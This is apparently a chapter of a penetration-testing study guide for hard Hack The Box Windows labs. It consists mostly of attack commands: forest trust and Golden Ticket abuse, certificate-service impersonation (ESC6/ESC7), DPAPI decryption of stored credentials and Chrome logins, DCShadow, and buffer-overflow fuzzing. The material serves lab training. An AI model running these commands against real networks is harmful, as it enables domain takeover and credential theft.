[◀ Prev: Hard Windows Machines](10-hard-machines.md) · [🏠 Index](README.md) · [Next: Active Directory Attacks ▶](12-active-directory-attacks.md)

---

# 11 · Insane Windows Machines

### Insane Windows Machine Mindset

Insane Windows machines require deep AD expertise combined with binary exploitation, creative chaining of near-zero-day techniques, or obscure Windows internals knowledge. You will encounter multi-domain forest environments, complex AD CS chains (ESC6-ESC8), advanced DPAPI exploitation, custom protocols, or Windows kernel vulnerabilities. Research is mandatory — read CVE details, exploit papers, and AD attack blogs. Expect days of work. The methodology is the same but depth is maximum.

## 11.1 Forest Trust Attacks

```bash
# Enumerate trusts
Get-DomainTrust
Get-ForestTrust
nltest /domain_trusts

impacket-GetUserSPNs domain.local/user:pass -dc-ip $TARGET -target-domain
childomain.local

# SID History abuse across trusts
# If bidirectional trust or forest trust with SID filtering disabled:
# Add Enterprise Admins SID to SID history of controlled account

# Cross-forest Kerberoasting
impacket-GetUserSPNs trusteddomain.local/user:pass -dc-ip TRUSTED_DC -request

# Child domain to parent domain escalation
# Get child domain krbtgt hash -> create inter-realm TGT
mimikatz.exe 'lsadump::dcsync /domain:child.domain.local /user:krbtgt' exit
# Create Golden Ticket with Enterprise Admins SID
mimikatz.exe 'kerberos::golden /user:Administrator /domain:child.domain.local \
  /sid:CHILD_SID /krbtgt:CHILD_KRBTGT_HASH \
  /sids:S-1-5-21-PARENT_SID-519 /ptt' exit
# S-1-5-21-PARENT_SID-519 = Enterprise Admins SID
```

## 11.2 Advanced AD CS Attacks (ESC5-ESC8)

### Esc6 — Editf_attributesubjectaltname2

```bash
# ESC6: CA has EDITF_ATTRIBUTESUBJECTALTNAME2 flag set
# Allows SAN in ANY certificate request -> request cert as any user

# Check flag
certipy find -username user@domain.local -password pass -dc-ip $TARGET -text | grep -i
'editf'

# Exploit: request cert as DA using any template with Client Authentication EKU
certipy req -username user@domain.local -password pass -dc-ip $TARGET \
  -ca 'CANAME' -template 'User' -upn 'administrator@domain.local'
certipy auth -pfx administrator.pfx -domain domain.local -dc-ip $TARGET
```

### ESC7 — Vulnerable CA ACL

```bash
# ESC7: User has ManageCA or ManageCertificates rights on CA

# If ManageCA: enable EDITF_ATTRIBUTESUBJECTALTNAME2 flag
certipy ca -username user@domain.local -password pass -dc-ip $TARGET \
  -ca 'CANAME' -enable-flag EDITF_ATTRIBUTESUBJECTALTNAME2

# Then exploit as ESC6

# If ManageCertificates: approve a pending request
certipy ca -username user@domain.local -password pass -dc-ip $TARGET \
  -ca 'CANAME' -issue-request REQ_ID
certipy req -username user@domain.local -password pass -dc-ip $TARGET \
  -ca 'CANAME' -retrieve REQ_ID
```

## 11.3 Advanced DPAPI Exploitation

```bash
# DPAPI full chain — decrypt user secrets from domain context

# Step 1: Get domain backup key (requires DA)
impacket-dpapi backupkeys --export -t domain.local/Administrator:pass@DC_IP
# Saves: domain_backup_key.pvk

# Step 2: Decrypt user's master key using backup key
impacket-dpapi masterkey -file
C:\Users\user\AppData\Roaming\Microsoft\Protect\SID\masterkey_file \
  -pvk domain_backup_key.pvk

# Step 3: Decrypt credentials with master key
impacket-dpapi credential -file
C:\Users\user\AppData\Local\Microsoft\Credentials\CREDFILE \
  -key MASTERKEY

# Alternative: Mimikatz full DPAPI chain on system
.\mimikatz.exe
# privilege::debug
# sekurlsa::dpapi
# vault::list
# vault::cred
# dpapi::chrome /in:'C:\..\AppData\Local\Google\Chrome\User Data\Default\Login Data'
```

## 11.4 DCShadow (Insane Level)

```bash
# DCShadow: Register a rogue DC -> push malicious AD changes
# Requires DA or specific RBAC rights -> very advanced attack

# Prerequisites: DA account + two sessions

# Session 1 — Push changes as rogue DC
.\mimikatz.exe 'lsadump::dcshadow /object:targetuser /attribute:primaryGroupID
/value:512' exit

# Session 2 — Trigger replication
.\mimikatz.exe 'lsadump::dcshadow /push' exit

# Common uses:
# - Add user to Domain Admins via primaryGroupID
# - Set AdminSDHolder ACL for persistence
# - Modify SIDHistory for lateral movement

# Detection: Nearly invisible — doesn't touch standard DC security event log
```

## 11.5 Custom Binary Exploitation on Windows

```bash
# If HTB Insane machine has a custom service/binary:

# Static analysis

file custom_service.exe
strings custom_service.exe | less
# Identify: architecture, compiler, libraries, error strings

# Check binary protections
checksec --file=custom_service.exe
# ASLR, DEP/NX, SafeSEH, CFG, RELRO

# Network service fuzzing (if it listens on a port)
nc $TARGET PORT
python3 -c 'print("A"*1000)' | nc $TARGET PORT

# Attach with x64dbg or WinDbg remotely
# Or transfer to local Windows VM for debugging

# Pattern creation for offset finding
msf-pattern_create -l 3000 | nc $TARGET PORT
msf-pattern_offset -q <EIP_VALUE>

# Immunity Debugger + mona.py for Windows BOF
# !mona modules        -> find module without protections
# !mona jmp -r esp     -> find JMP ESP gadget
# !mona bytearray      -> generate bad char list
```

---

[◀ Prev: Hard Windows Machines](10-hard-machines.md) · [🏠 Index](README.md) · [Next: Active Directory Attacks ▶](12-active-directory-attacks.md)
